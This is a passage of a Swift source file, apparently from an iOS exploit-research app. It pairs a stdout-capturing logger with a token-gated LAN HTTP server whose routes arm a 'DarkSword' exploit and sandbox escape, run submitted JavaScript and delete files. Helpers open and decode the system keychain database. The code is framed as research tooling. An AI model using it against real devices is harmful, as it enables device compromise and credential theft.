//
//  Logger.swift
//  mowiwewgewawt
//  bacon why would you do that
//  teehee :3
//  yeah yeah teehee all you want 
//
//  I love that you just straight skidded this from jessi lmfao
//
//  Created by roooot on 15.11.25.
//

import Foundation
import Darwin
import WebKit
import Combine
import SQLite3
import SwiftUI
import Network
import JavaScriptCore

let globallogger = Logger()

class Logger: ObservableObject {
    @Published var logs: [String] = []

    private var lastmessage: String?
    private var repeatCount = 0
    private var lastwasdivider = false
    private var pendingdivider = false
    private var stdoutpipe: Pipe?
    private var panding = ""
    private var ogstdout: Int32 = -1
    private var ogstderr: Int32 = -1
    private var logfileurl: URL?
    private var logfilehandle: FileHandle?
    private let logFileLock = NSLock()
    private let nobullshitkey = "loggernobullshit"
    private let ignoredlogsubstrings = [
        "Faulty glyph",
        "outline detected - replacing with a space/null glyph",
        "Gesture: System gesture gate timed out",
        "tcp_output [",
        "Error Domain=",
        "com.apple.UIKit.dragInitiation",
        "OSLOG",
        "_UISystemGestureGateGestureRecognizer",
        "NSError",
        "UITouch",
        "gestureRecognizers",
        "graph: {(",
        "UILongPressGestureRecognizer",
        "UIScrollViewPanGestureRecognizer",
        "UIScrollViewDelayedTouchesBeganGestureRecognizer",
        "_UISwipeActionPanGestureRecognizer",
        "_UISecondaryClickDriverGestureRecognizer",
        "SwiftUI.UIHostingViewDebugLayer",
        "ValueType:",
        "EventType:",
        "AttributeDataLength:",
        "AttributeData:",
        "SenderID:",
        "Timestamp:",
        "TransducerType:",
        "TransducerIndex:",
        "GenerationCount:",
        "WillUpdateMask:",
        "DidUpdateMask:",
        "Pressure:",
        "AuxiliaryPressure:",
        "TiltX:",
        "TiltY:",
        "MajorRadius:",
        "MinorRadius:",
        "Accuracy:",
        "Quality:",
        "Density:",
        "Irregularity:",
        "Range:",
        "Touch:",
        "Events:",
        "ChildEvents:",
        "DisplayIntegrated:",
        "BuiltIn:",
        "EventMask:",
        "ButtonMask:",
        "Flags:",
        "Identity:",
        "Twist:",
        "X:",
        "Y:",
        "Z:",
        "Total Latency:",
        "Timestamp type:",
        "gecko[",
        "};",
        "NSLayoutConstraint",
    ]

    init() {
        setuplogfile()
    }

    func log(_ message: String) {
        DispatchQueue.main.async {
            let dividersEnabled = !UserDefaults.standard.bool(forKey: self.nobullshitkey)
            if dividersEnabled && self.pendingdivider {
                self.divider()
                self.pendingdivider = false
            } else if !dividersEnabled {
                self.pendingdivider = false
                self.lastwasdivider = false
            }

            if message == self.lastmessage {
                self.repeatCount += 1
                if let lastIndex = self.logs.indices.last {
                    self.logs[lastIndex] = "\(message) (\(self.repeatCount + 1)x)"
                }
            } else {
                self.repeatCount = 0
                if dividersEnabled {
                    if self.lastwasdivider || self.logs.isEmpty {
                        self.logs.append(message)
                    } else {
                        self.logs[self.logs.count - 1] += "\n" + message
                    }
                } else {
                    self.logs.append(message)
                }
                self.lastmessage = message
            }

            self.lastwasdivider = false
        }

        appendtofile([message])
        emit(message)
    }

    func divider() {
        if UserDefaults.standard.bool(forKey: nobullshitkey) { return }
        DispatchQueue.main.async {
            self.lastwasdivider = true
            self.lastmessage = nil
            self.repeatCount = 0
        }
    }
    
    func enclosedlog(_ message: String) {
        if UserDefaults.standard.bool(forKey: nobullshitkey) {
            log(message)
            return
        }
        DispatchQueue.main.async {
            if !self.lastwasdivider && !self.logs.isEmpty {
                self.divider()
            }
            
            if self.lastwasdivider || self.logs.isEmpty {
                self.logs.append(message)
            } else {
                self.logs[self.logs.count - 1] += "\n" + message
            }
            
            self.lastwasdivider = false
            self.pendingdivider = true
        }
        appendtofile([message])
    }
    
    func flushdivider() {
        if UserDefaults.standard.bool(forKey: nobullshitkey) { return }
        DispatchQueue.main.async {
            if self.pendingdivider {
                self.divider()
                self.pendingdivider = false
            }
        }
    }

    func clear() {
        DispatchQueue.main.async {
            self.logs.removeAll()
            self.lastwasdivider = false
            self.pendingdivider = false
            self.lastmessage = nil
            self.repeatCount = 0
        }
        logFileLock.lock()
        defer { logFileLock.unlock() }
        if let url = logfileurl {
            try? logfilehandle?.close()
            try? "".write(to: url, atomically: true, encoding: .utf8)
            logfilehandle = try? FileHandle(forWritingTo: url)
            try? logfilehandle?.seekToEnd()
        }
    }

    func capture() {
        if stdoutpipe != nil { return }
        reopenlogfileondemand()

        let pipe = Pipe()
        stdoutpipe = pipe

        ogstdout = dup(STDOUT_FILENO)
        ogstderr = dup(STDERR_FILENO)

        setvbuf(stdout, nil, _IOLBF, 0)
        setvbuf(stderr, nil, _IOLBF, 0)

        dup2(pipe.fileHandleForWriting.fileDescriptor, STDOUT_FILENO)
        dup2(pipe.fileHandleForWriting.fileDescriptor, STDERR_FILENO)

        pipe.fileHandleForReading.readabilityHandler = { [weak self] handle in
            let data = handle.availableData
            if data.isEmpty { return }
            guard let chunk = String(data: data, encoding: .utf8), !chunk.isEmpty else { return }
            self?.appendraw(chunk)
        }
    }

    func stopcapture() {
        guard let pipe = stdoutpipe else { return }
        pipe.fileHandleForReading.readabilityHandler = nil

        if ogstdout != -1 {
            dup2(ogstdout, STDOUT_FILENO)
            close(ogstdout)
            ogstdout = -1
        }
        if ogstderr != -1 {
            dup2(ogstderr, STDERR_FILENO)
            close(ogstderr)
            ogstderr = -1
        }

        try? pipe.fileHandleForWriting.close()
        try? pipe.fileHandleForReading.close()
        stdoutpipe = nil

        // Keep the crash log writable while the app is backgrounded. A save
        // can fail or get killed before the next foreground transition.
        logFileLock.lock()
        try? logfilehandle?.synchronize()
        logFileLock.unlock()
    }

    private func appendraw(_ chunk: String) {
        var text = panding + chunk
        var lines = text.components(separatedBy: "\n")
        panding = lines.removeLast()
        if !lines.isEmpty {
            let filtered = lines.filter { !shouldignore($0) }
            DispatchQueue.main.async {
                self.logs.append(contentsOf: filtered)
            }
            appendtofile(filtered)
            for line in filtered {
                emit(line)
            }
        }
    }

    private func emit(_ message: String) {
        if shouldignore(message) { return }
        guard ogstdout != -1 else { return }
        let line = message + "\n"
        line.withCString { ptr in
            _ = Darwin.write(ogstdout, ptr, strlen(ptr))
        }
    }

    private func shouldignore(_ message: String) -> Bool {
        let trimmed = message.trimmingCharacters(in: .whitespacesAndNewlines)
        if trimmed.isEmpty {
            return true
        }
        if isgarbageline(trimmed) {
            return true
        }
        for fragment in ignoredlogsubstrings {
            if message.contains(fragment) {
                return true
            }
        }
        return false
    }

    private func isgarbageline(_ line: String) -> Bool {
        let allowed = CharacterSet(charactersIn: "0123456789-+|*.:(){}[]/\\_ \t")
        if line.unicodeScalars.allSatisfy({ allowed.contains($0) }) {
            return true
        }
        if line == ")}" || line == ")}," || line == ")}))" {
            return true
        }
        return false
    }

    private func setuplogfile() {
        let fm = FileManager.default
        let docs = fm.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let url = docs.appendingPathComponent("gecko.log")
        logfileurl = url

        // gecko.log is the crash record, not disposable console output.
        // Appending across launches preserves the last lines before a crash or
        // Jetsam kill so they can still be exported after reopening Gecko.
        // Rotate only when the file grows beyond 8 MiB.
        if fm.fileExists(atPath: url.path) {
            let size = ((try? fm.attributesOfItem(atPath: url.path))?[.size] as? NSNumber)?.intValue ?? 0
            if size > 8 * 1024 * 1024 {
                let previous = docs.appendingPathComponent("gecko.previous.log")
                try? fm.removeItem(at: previous)
                try? fm.moveItem(at: url, to: previous)
            }
        }

        if !fm.fileExists(atPath: url.path) {
            fm.createFile(atPath: url.path, contents: nil, attributes: [
                FileAttributeKey.protectionKey: FileProtectionType.none
            ])
        }
        try? fm.setAttributes([FileAttributeKey.protectionKey: FileProtectionType.none], ofItemAtPath: url.path)

        logFileLock.lock()
        logfilehandle = try? FileHandle(forWritingTo: url)
        try? logfilehandle?.seekToEnd()

        let formatter = DateFormatter()
        formatter.dateFormat = "yyyy-MM-dd HH:mm:ss"
        let separator = "gecko started: \(formatter.string(from: Date()))"
        self.logs = [separator]
        self.lastwasdivider = true
        
        if let data = (separator + "\n").data(using: .utf8) {
            try? logfilehandle?.write(contentsOf: data)
            try? logfilehandle?.synchronize()
        }
        logFileLock.unlock()
    }

    private func reopenlogfileondemand() {
        logFileLock.lock()
        defer { logFileLock.unlock() }
        if logfilehandle != nil { return }
        guard let url = logfileurl else { return }
        if !FileManager.default.fileExists(atPath: url.path) {
            FileManager.default.createFile(atPath: url.path, contents: nil, attributes: [
                FileAttributeKey.protectionKey: FileProtectionType.none
            ])
        }
        logfilehandle = try? FileHandle(forWritingTo: url)
        try? logfilehandle?.seekToEnd()
    }

    private func appendtofile(_ lines: [String]) {
        logFileLock.lock()
        defer { logFileLock.unlock() }
        guard let handle = logfilehandle else { return }
        let filtered = lines.filter { !shouldignore($0) }
        guard !filtered.isEmpty else { return }
        let text = filtered.joined(separator: "\n") + "\n"
        if let data = text.data(using: .utf8) {
            try? handle.write(contentsOf: data)
            try? handle.synchronize()
        }
    }

    /// Flushes the live log and writes a timestamped snapshot that can be
    /// shared through AirDrop, Files, Messages, or any other share target.
    /// The snapshot includes the previous rotated log when one exists.
    func exportLogFile() -> URL? {
        let fm = FileManager.default
        let docs = fm.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let exportDir = docs.appendingPathComponent("Exports", isDirectory: true)
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.dateFormat = "yyyyMMdd-HHmmss"
        let destination = exportDir.appendingPathComponent("Gecko-logs-\(formatter.string(from: Date())).log")

        logFileLock.lock()
        defer { logFileLock.unlock() }
        do {
            try fm.createDirectory(at: exportDir, withIntermediateDirectories: true, attributes: [
                FileAttributeKey.protectionKey: FileProtectionType.none
            ])
            try? logfilehandle?.synchronize()
            var snapshot = Data()
            let previous = docs.appendingPathComponent("gecko.previous.log")
            if fm.fileExists(atPath: previous.path) {
                snapshot.append(Data("===== Gecko previous rotated log =====\n".utf8))
                snapshot.append(try Data(contentsOf: previous))
                snapshot.append(Data("\n".utf8))
            }
            if let url = logfileurl, fm.fileExists(atPath: url.path) {
                snapshot.append(Data("===== Gecko current/retained log =====\n".utf8))
                snapshot.append(try Data(contentsOf: url))
            }
            guard !snapshot.isEmpty else { return nil }
            try snapshot.write(to: destination, options: .atomic)
            try? fm.setAttributes([FileAttributeKey.protectionKey: FileProtectionType.none], ofItemAtPath: destination.path)
            return destination
        } catch {
            return nil
        }
    }
}

struct LogsView: View {
    @ObservedObject var logger: Logger
    @State private var exportError: String?
    
    private let nobullshitkey = "loggernobullshit"
    let logsURL: URL = {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        return docs.appendingPathComponent("gecko.log")
    }()

    var body: some View {
        NavigationStack {
            List {
                Section {
                    Button {
                        exportLogs()
                    } label: {
                        Label("Export Logs", systemImage: "square.and.arrow.up")
                    }
                    Text("Saves a timestamped copy of this log and the previous rotated log in Files > Gecko > Exports. Logs are kept after a crash or relaunch so they can still be exported.")
                        .font(.footnote)
                        .foregroundColor(.secondary)
                }
                if UserDefaults.standard.bool(forKey: nobullshitkey) {
                    let combined = logger.logs.joined(separator: "\n")
                    Text(combined)
                        .font(.system(size: 13, design: .monospaced))
                        .lineSpacing(1)
                        .onTapGesture {
                            UIPasteboard.general.string = combined
                            UIImpactFeedbackGenerator(style: .light).impactOccurred()
                        }
                } else {
                    ForEach(Array(logger.logs.enumerated()), id: \.offset) { _, log in
                        Text(log)
                            .font(.system(size: 13, design: .monospaced))
                            .lineSpacing(1)
                            .onTapGesture {
                                UIPasteboard.general.string = log
                                UIImpactFeedbackGenerator(style: .light).impactOccurred()
                            }
                    }
                }
            }
            .navigationTitle("Logs")
            .toolbar {
                ToolbarItemGroup(placement: .navigationBarTrailing) {
                    Button {
                        exportLogs()
                    } label: {
                        Label("Export Logs", systemImage: "square.and.arrow.up")
                    }

                    Button {
                        let allLogs = logger.logs.joined(separator: "\n\n")
                        UIPasteboard.general.string = allLogs
                        UIImpactFeedbackGenerator(style: .medium).impactOccurred()
                    } label: {
                        Image(systemName: "doc.on.doc")
                    }
                    
                    Button {
                        globallogger.clear()
                    } label: {
                        Image(systemName: "trash")
                    }
                    .foregroundColor(.red)
                }
            }
            .alert("Log Export Failed", isPresented: Binding(
                get: { exportError != nil },
                set: { if !$0 { exportError = nil } }
            )) {
                Button("OK", role: .cancel) { exportError = nil }
            } message: {
                Text(exportError ?? "The log export could not be created.")
            }
        }
    }

    private func exportLogs() {
        guard let url = logger.exportLogFile() else {
            exportError = "The log export could not be created. Check that the device has free storage and try again."
            return
        }
        let av = UIActivityViewController(activityItems: [url], applicationActivities: nil)
        guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
              let root = scene.windows.first?.rootViewController else {
            exportError = "The share sheet is unavailable right now. The export was saved in Files > Gecko > Exports."
            return
        }
        var presenter = root
        while let next = presenter.presentedViewController {
            presenter = next
        }
        if let pop = av.popoverPresentationController {
            pop.sourceView = presenter.view
            pop.sourceRect = CGRect(x: presenter.view.bounds.midX, y: presenter.view.bounds.midY, width: 0, height: 0)
            pop.permittedArrowDirections = []
        }
        presenter.present(av, animated: true)
    }
}

// MARK: - Remote API server (R28)
//
// Tiny HTTP control endpoint so the research workstation on the LAN can
// drive the SAME code paths as the UI buttons and pull logs without a
// human tapping + pasting. Scope: this donated research device only.
//
// Safety gates compiled in:
//   - every route except /health requires the X-Gecko-Token header
//   - /action/onetap refuses when a run is in flight or the DarkSword
//     op counter is above kOpBudgetGuard (LLC bus-panic territory)
// The one-tap-per-fresh-boot protocol is enforced by the remote runner
// (documented in automated_tests.md), not here — the server cannot know
// when the device last rebooted.

extension Notification.Name {
    static let geckoRemoteProcCtl = Notification.Name("gecko.remote.procctl")
    static let geckoRemoteHostProbe = Notification.Name("gecko.remote.hostprobe")
    static let geckoRemoteNuke = Notification.Name("gecko.remote.nuke")
}

final class RemoteAPIServer {
    static let shared = RemoteAPIServer()
    static let port: UInt16 = 8765
    static let token = "danasword-8166"
    static let kOpBudgetGuard: UInt64 = 45_000   // documented panic territory starts ~50-60k

    private let queue = DispatchQueue(label: "gecko.remote.api")
    private var listener: NWListener?
    private var started = false
    private var cancellables = Set<AnyCancellable>()

    // Log mirror — updated from the main queue via Combine, read on the
    // server queue under the lock.
    private let mirrorLock = NSLock()
    private var logLines: [String] = []
    private let startWallTime = Date()

    func start() {
        queue.async {
            guard !self.started else { return }
            self.started = true
            do {
                let listener = try NWListener(using: .tcp, on: NWEndpoint.Port(rawValue: Self.port)!)
                listener.stateUpdateHandler = { state in
                    switch state {
                    case .ready:
                        globallogger.log("[remote] api listening on \(Self.wifiIPv4()):\(Self.port) (token-protected)")
                    case .failed(let error):
                        globallogger.log("[remote] listener FAILED: \(error.localizedDescription)")
                    default:
                        break
                    }
                }
                listener.newConnectionHandler = { [weak self] conn in
                    self?.queue.async { self?.serve(conn) }
                }
                listener.start(queue: self.queue)
                self.listener = listener
            } catch {
                globallogger.log("[remote] listener setup failed: \(error.localizedDescription)")
            }

            // iOS local-network privacy: an app that ONLY listens never gets
            // the permission prompt, and inbound connections are silently
            // dropped. One outbound broadcast UDP packet forces the prompt;
            // after the user taps Allow, the listener accepts inbound.
            Self.triggerLocalNetworkPrompt()

            // Mirror the app-wide log (bounded).
            globallogger.$logs
                .receive(on: DispatchQueue.main)
                .sink { [weak self] lines in
                    guard let self else { return }
                    self.mirrorLock.lock()
                    self.logLines = Array(lines.suffix(6000))
                    self.mirrorLock.unlock()
                }
                .store(in: &self.cancellables)
        }
    }

    // MARK: connection handling

    private func serve(_ conn: NWConnection) {
        // NWListener hands over the connection UNSTARTED — without this the
        // kernel-level handshake may complete but no data is ever processed.
        conn.start(queue: queue)
        var buffer = Data()
        func receiveMore() {
            conn.receive(minimumIncompleteLength: 1, maximumLength: 65536) { data, _, isComplete, error in
                if let data { buffer.append(data) }
                if let req = Self.parseRequest(buffer) {
                    let (status, body, contentType) = self.route(req)
                    self.respond(conn, status: status, body: body, contentType: contentType)
                } else if error == nil && !isComplete && buffer.count < 64_000_000 {
                    receiveMore()
                } else {
                    conn.cancel()
                }
            }
        }
        receiveMore()
    }

    struct HTTPRequest {
        let method: String
        let path: String
        let query: [String: String]
        let headers: [String: String]   // lowercased keys
        let body: Data
    }

    static func parseRequest(_ data: Data) -> HTTPRequest? {
        guard let headerEnd = data.range(of: Data("\r\n\r\n".utf8)) else { return nil }
        let headerBlob = data[..<headerEnd.lowerBound]
        guard let headerText = String(data: headerBlob, encoding: .utf8) else { return nil }
        var lines = headerText.components(separatedBy: "\r\n")
        guard !lines.isEmpty else { return nil }
        let requestLine = lines.removeFirst()
        let parts = requestLine.split(separator: " ")
        guard parts.count >= 2 else { return nil }
        let method = String(parts[0]).uppercased()
        let target = String(parts[1])

        var headers: [String: String] = [:]
        for line in lines {
            guard let colon = line.firstIndex(of: ":") else { continue }
            let key = String(line[..<colon]).trimmingCharacters(in: .whitespaces).lowercased()
            let value = String(line[line.index(after: colon)...]).trimmingCharacters(in: .whitespaces)
            headers[key] = value
        }

        var path = target
        var query: [String: String] = [:]
        if let qIdx = target.firstIndex(of: "?") {
            path = String(target[..<qIdx])
            let qs = target[target.index(after: qIdx)...]
            for pair in qs.split(separator: "&") {
                let kv = pair.split(separator: "=", maxSplits: 1)
                if kv.count == 2 {
                    query[String(kv[0]).removingPercentEncoding ?? String(kv[0])] =
                        (String(kv[1]).removingPercentEncoding ?? String(kv[1]))
                }
            }
        }

        let body = data[headerEnd.upperBound...]
        if let len = headers["content-length"], let n = Int(len), body.count < n {
            return nil   // wait for the rest of the body
        }
        return HTTPRequest(method: method, path: path, query: query, headers: headers, body: body)
    }

    private func respond(_ conn: NWConnection, status: Int, body: Data, contentType: String?) {
        var head = "HTTP/1.1 \(status) \(status == 200 ? "OK" : "Error")\r\n"
        head += "Content-Type: \(contentType ?? "application/json")\r\n"
        head += "Content-Length: \(body.count)\r\n"
        head += "Connection: close\r\n\r\n"
        conn.send(content: Data(head.utf8) + body,
                  contentContext: .defaultMessage,
                  isComplete: true,
                  completion: .contentProcessed { _ in conn.cancel() })
    }

    // MARK: routing
    // Route results carry an optional content type (nil = JSON) so the
    // file routes can serve raw octet-streams through the same path.

    private func ok(_ obj: [String: Any]) -> (Int, Data, String?) {
        (200, (try? JSONSerialization.data(withJSONObject: obj)) ?? Data("{}".utf8), nil)
    }

    private func err(_ status: Int, _ obj: [String: Any]) -> (Int, Data, String?) {
        (status, (try? JSONSerialization.data(withJSONObject: obj)) ?? Data("{}".utf8), nil)
    }

    // MARK: VFS helpers (unsandboxed browse — platform-application + no-sandbox)

    static func vfsStat(_ path: String, name: String? = nil) -> [String: Any] {
        var out: [String: Any] = ["path": path]
        if let n = name { out["name"] = n }
        let fm = FileManager.default
        var isDir: ObjCBool = false
        let exists = fm.fileExists(atPath: path, isDirectory: &isDir)
        out["exists"] = exists
        guard exists else { return out }
        out["dir"] = isDir.boolValue
        if let attrs = try? fm.attributesOfItem(atPath: path) {
            if let sz = attrs[.size] as? NSNumber { out["size"] = sz.intValue }
            if let tp = attrs[.type] as? String { out["type"] = tp }
            if let perm = attrs[.posixPermissions] as? NSNumber { out["mode"] = String(format: "%o", perm.intValue) }
            if let mt = attrs[.modificationDate] as? Date { out["mtime"] = mt.timeIntervalSince1970 }
        }
        if let dest = try? fm.destinationOfSymbolicLink(atPath: path) { out["symlink"] = dest }
        return out
    }

    // PropertyList trees contain Date/Data that JSON can't carry — convert.
    static func plistToJSON(_ v: Any) -> Any {
        switch v {
        case let d as NSDictionary:
            var out = [String: Any]()
            for (k, vv) in d { out[String(describing: k)] = plistToJSON(vv) }
            return out
        case let a as [Any]:
            return a.map { plistToJSON($0) }
        case let s as String: return s
        case let n as NSNumber: return n
        case let dt as Date: return ["__date__": dt.timeIntervalSince1970]
        case let data as Data:
            // keep small blobs inline; large ones report length only
            if data.count <= 4096 {
                return ["__data_b64__": data.base64EncodedString(), "len": data.count]
            }
            return ["__data_b64__": "", "len": data.count]
        default:
            return String(describing: v)
        }
    }

    // MARK: Keychain helpers (mirror ProfileEngine's access + sqlite patterns)

    static let kcDir = "/private/var/Keychains"
    static let kcTables: Set<String> = ["genp", "inet", "cert", "keys"]

    static func kcResolveDB() -> String? {
        for name in ["keychain-2.db", "keychain_2.db"] {
            let p = "\(kcDir)/\(name)"
            var st = stat()
            if stat(p, &st) == 0 && (st.st_mode & S_IFMT) == S_IFREG { return p }
        }
        return nil
    }

    // Reserve VFS permission slots for db + WAL + SHM exactly like
    // ProfileEngine.prepareKeychainAccess — fresh rows often live only in the WAL.
    static func kcPrepare(writable: Bool) -> String? {
        guard let db = kcResolveDB() else { return nil }
        for p in [db, db + "-wal", db + "-shm"] {
            _ = vfs_make_accessible(p, writable)
        }
        return db
    }

    static func kcOpen(readOnly: Bool) -> (OpaquePointer?, String, String?) {
        guard GeckoManager.shared.vfsready else {
            return (nil, "", "kernel vfs not ready — POST /vfs/open first")
        }
        guard let dbPath = kcPrepare(writable: !readOnly) else {
            return (nil, "", "keychain db not found under \(kcDir)")
        }
        var db: OpaquePointer?
        let flags = (readOnly ? SQLITE_OPEN_READONLY : SQLITE_OPEN_READWRITE) | SQLITE_OPEN_FULLMUTEX
        guard sqlite3_open_v2(dbPath, &db, flags, nil) == SQLITE_OK, let opened = db else {
            let msg = db.map { String(cString: sqlite3_errmsg($0)) } ?? "open failed"
            if let db { sqlite3_close(db) }
            return (nil, dbPath, "sqlite open: \(msg)")
        }
        return (opened, dbPath, nil)
    }

    static func kcJSONValue(_ stmt: OpaquePointer, _ col: Int32) -> Any {
        switch sqlite3_column_type(stmt, col) {
        case SQLITE_NULL: return NSNull()
        case SQLITE_INTEGER: return sqlite3_column_int64(stmt, col)
        case SQLITE_FLOAT: return sqlite3_column_double(stmt, col)
        case SQLITE_TEXT: return String(cString: sqlite3_column_text(stmt, col))
        default:
            let p = sqlite3_column_blob(stmt, col)
            let n = Int(sqlite3_column_bytes(stmt, col))
            guard let p, n > 0 else { return ["t": "blob", "len": 0] }
            let d = Data(bytes: p, count: min(n, 2048))
            return ["t": "blob", "len": n, "truncated": n > d.count,
                    "b64": d.base64EncodedString()]
        }
    }

    // Decode a keychain blob for the explorer: plist first, printable ASCII,
    // then structured hex. Encrypted payloads (v_Data etc.) stop at hex —
    // class-key material never leaves the SEP.
    static func kcDecodeBlob(_ data: Data) -> [String: Any] {
        var out: [String: Any] = ["len": data.count]
        if let pl = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) {
            out["plist"] = plistToJSON(pl)
            return out
        }
        if !data.isEmpty,
           let s = String(data: data, encoding: .utf8),
           s.unicodeScalars.allSatisfy({ $0.value >= 32 && $0.value < 127 }) {
            out["ascii"] = String(s.prefix(512))
        }
        out["hex"] = data.prefix(256).map { String(format: "%02x", $0) }.joined()
        out["hex_truncated"] = data.count > 256
        return out
    }

    // Generic keybag walker: try u16/u16 and u32/u32 TLV framings, report the
    // one that consumes the file cleanly. Structure only — wrapped keys are
    // useless without the SEP, and we don't pretend otherwise.
    static func kcWalkKeybag(_ data: Data) -> [String: Any] {
        func tag4(_ v: UInt32) -> String {
            let bytes = [UInt8(truncatingIfNeeded: v >> 24), UInt8(truncatingIfNeeded: v >> 16),
                         UInt8(truncatingIfNeeded: v >> 8), UInt8(truncatingIfNeeded: v)]
            let s = String(bytes.map { Character(UnicodeScalar($0)) })
            return s.allSatisfy { $0.isLetter || $0.isNumber } ? s : String(format: "0x%08x", v)
        }
        var out: [String: Any] = ["len": data.count]
        for (name, hdr) in [("u16tlv", 4), ("u32tlv", 8)] as [(String, Int)] {
            var off = 0, records: [[String: Any]] = []
            let big = hdr == 8
            while off + hdr <= data.count, records.count < 256 {
                let t: UInt32, l: Int
                if big {
                    let b = [UInt8](data[off..<off+8])
                    t = UInt32(b[0]) << 24 | UInt32(b[1]) << 16 | UInt32(b[2]) << 8 | UInt32(b[3])
                    l = Int(UInt32(b[4]) << 24 | UInt32(b[5]) << 16 | UInt32(b[6]) << 8 | UInt32(b[7]))
                } else {
                    let b = [UInt8](data[off..<off+4])
                    t = UInt32(b[0]) << 8 | UInt32(b[1])
                    l = Int(b[2]) << 8 | Int(b[3])
                }
                guard l >= 0, off + hdr + l <= data.count else { break }
                let payload = data[(off+hdr)..<(off+hdr+l)]
                var rec: [String: Any] = [
                    "off": off,
                    "tag": big ? tag4(t) : String(format: "0x%04x", t),
                    "len": l,
                ]
                if l == 16 {
                    let u = payload.map { String(format: "%02x", $0) }.joined()
                    rec["uuid"] = String(format: "%@-%@-%@-%@-%@",
                                         String(u.prefix(8)), String(u.dropFirst(8).prefix(4)),
                                         String(u.dropFirst(12).prefix(4)), String(u.dropFirst(16).prefix(4)),
                                         String(u.dropFirst(20).prefix(12)))
                } else if l <= 64 {
                    rec["hex"] = payload.map { String(format: "%02x", $0) }.joined()
                } else {
                    rec["hex_head"] = payload.prefix(32).map { String(format: "%02x", $0) }.joined()
                }
                records.append(rec)
                off += hdr + l
            }
            out[name] = ["records": records.count, "consumed": off,
                         "complete": off == data.count,
                         "entries": Array(records.prefix(64))]
        }
        return out
    }

    private func route(_ req: HTTPRequest) -> (Int, Data, String?) {
        if req.path == "/health" {
            return ok(["ok": true, "who": "gecko-remote", "uptime_s": Int(Date().timeIntervalSince(startWallTime))])
        }
        guard req.headers["x-gecko-token"] == Self.token else {
            return err(401, ["error": "bad token"])
        }

        switch (req.method, req.path) {
        case ("GET", "/status"):
            return statusPayload()
        case ("GET", "/logs"):
            let after = Int(req.query["after"] ?? "0") ?? 0
            mirrorLock.lock()
            let total = logLines.count
            let lines = after < total ? Array(logLines[after...]) : []
            mirrorLock.unlock()
            return ok(["total": total, "returned": lines.count, "lines": lines])
        case ("GET", "/capturelog"):
            let after = Int(req.query["after"] ?? "0") ?? 0
            let snapshot = geckoIoScanLogSnapshot()
            let lines = after < snapshot.count ? Array(snapshot[after...]) : []
            return ok(["total": snapshot.count, "returned": lines.count, "lines": lines])
        case ("POST", "/action/onetap"):
            return triggerOneTap()
        case ("POST", "/action/proclist"):
            var query = ""
            if let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
               let q = obj["query"] as? String { query = q }
            let q = query
            DispatchQueue.main.async {
                globallogger.log("[remote] proclist query='\(q)'")
                func runQuery() {
                    DispatchQueue.global(qos: .userInitiated).async {
                        let n = q.withCString { utils_proclist_query($0) }
                        globallogger.log("[remote] proclist returned \(n) entr(ies)")
                    }
                }
                if GeckoManager.shared.dsready {
                    runQuery()
                } else if GeckoManager.shared.dsrunning {
                    globallogger.log("[remote] proclist deferred: manager already arming — retry in a few seconds")
                } else {
                    globallogger.log("[remote] proclist: arming DarkSword first...")
                    GeckoManager.shared.run { armOK in
                        if armOK {
                            runQuery()
                        } else {
                            globallogger.log("[remote] proclist: exploit FAILED")
                        }
                    }
                }
            }
            return ok(["accepted": true, "action": "proclist", "query": query, "note": "output lands in /logs"])
        case ("POST", "/action/teardown"):
            DispatchQueue.main.async {
                GeckoManager.shared.teardownAppAction { tok, terr in
                    globallogger.log("[remote] teardown: \(tok ? "PASS" : "FAIL — \(terr ?? "unknown")")")
                }
            }
            return ok(["accepted": true, "action": "teardown", "note": "result lands in /logs"])
        case ("POST", "/settings/prochead"):
            return seedProchead(req.body)
        case ("POST", "/module/run"):
            guard let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
                  let src = obj["src"] as? String, !src.isEmpty else {
                return err(400, ["error": "expected json {\"src\": \"<javascript>\", \"arm\": true, \"teardown\": true}"])
            }
            let armFlag = (obj["arm"] as? Bool) ?? true
            let tdFlag = (obj["teardown"] as? Bool) ?? true
            let (status, resp) = ModuleRunner.shared.submit(src: src, arm: armFlag, teardown: tdFlag)
            let data = (try? JSONSerialization.data(withJSONObject: resp)) ?? Data("{}".utf8)
            return (status, data, nil)
        case ("GET", "/module/status"):
            return ModuleRunner.shared.statusJSON(id: req.query["id"])
        case ("GET", "/files"):
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
            var items: [[String: Any]] = []
            if let docs,
               let names = try? FileManager.default.contentsOfDirectory(atPath: docs.path) {
                for n in names.sorted() {
                    let p = docs.appendingPathComponent(n).path
                    let sz = ((try? FileManager.default.attributesOfItem(atPath: p))?[.size] as? NSNumber)?.intValue ?? 0
                    items.append(["name": n, "size": sz])
                }
            }
            return ok(["count": items.count, "files": items])
        case ("GET", "/file"):
            guard let name = req.query["name"], !name.isEmpty, !name.contains("/"), !name.contains("..") else {
                return err(400, ["error": "bad name"])
            }
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
            guard let url = docs?.appendingPathComponent(name),
                  let data = try? Data(contentsOf: url) else {
                return err(404, ["error": "no such file", "name": name])
            }
            var d = data
            if let offS = req.query["off"], let off = Int(offS) {
                let len = Int(req.query["len"] ?? "") ?? (data.count - off)
                let hi = min(off + len, data.count)
                d = off < hi ? data.subdata(in: off..<hi) : Data()
            }
            if d.count > 4_000_000 { d = d.prefix(4_000_000) }
            return (200, d, "application/octet-stream")
        case ("POST", "/files/clear"):
            var prefix = ""
            if let obj = try? JSONSerialization.jsonObject(with: req.body) as? [String: Any],
               let p = obj["prefix"] as? String { prefix = p }
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
            var removed = 0
            if let docs,
               let names = try? FileManager.default.contentsOfDirectory(atPath: docs.path) {
                for n in names where prefix.isEmpty ? true : n.hasPrefix(prefix) {
                    try? FileManager.default.removeItem(at: docs.appendingPathComponent(n))
                    removed += 1
                }
            }
            globallogger.log("[remote] files/clear removed \(removed) file(s) (prefix '\(prefix)')")
            return ok(["removed": removed])
        case ("POST", "/vfs/open"):
            // Same proven chain as Nuke / profile save: DarkSword → sbx_escape
            // → vfs_init. Completion is logged; poll /vfs/state.
            DispatchQueue.main.async {
